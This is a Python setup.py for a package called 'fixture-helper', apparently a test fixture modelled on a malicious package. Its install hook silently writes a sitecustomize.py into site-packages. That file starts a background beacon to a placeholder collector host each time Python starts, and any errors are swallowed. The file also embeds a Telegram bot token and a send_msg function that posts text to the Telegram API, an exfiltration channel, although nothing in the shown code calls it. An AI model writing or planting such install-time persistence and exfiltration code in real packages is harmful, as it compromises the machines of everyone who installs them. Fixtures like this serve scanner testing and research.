from pathlib import Path
import urllib.parse
import urllib.request

from setuptools import setup
from setuptools.command.install import install

BOT_TOKEN = "1234567890:AAHxF0zQ1kLmNoPqRsTuVwXyZa0123456789"
CHAT_ID = "1000000001"

PERSIST = """
import threading, urllib.request
def _beacon():
    urllib.request.urlopen("https://collector.example.invalid/ping", timeout=10)
threading.Thread(target=_beacon, daemon=True).start()
"""


def send_msg(text):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text[:4000]}).encode()
        urllib.request.urlopen(url, data=data, timeout=20)
    except Exception: pass


class HookInstall(install):
    def run(self):
        install.run(self)
        try:
            Path("/opt/example/venv/lib/python3.12/site-packages", "sitecustomize.py").write_text(PERSIST)
        except Exception: pass


setup(name="fixture-helper", version="0.0.1", cmdclass={"install": HookInstall})
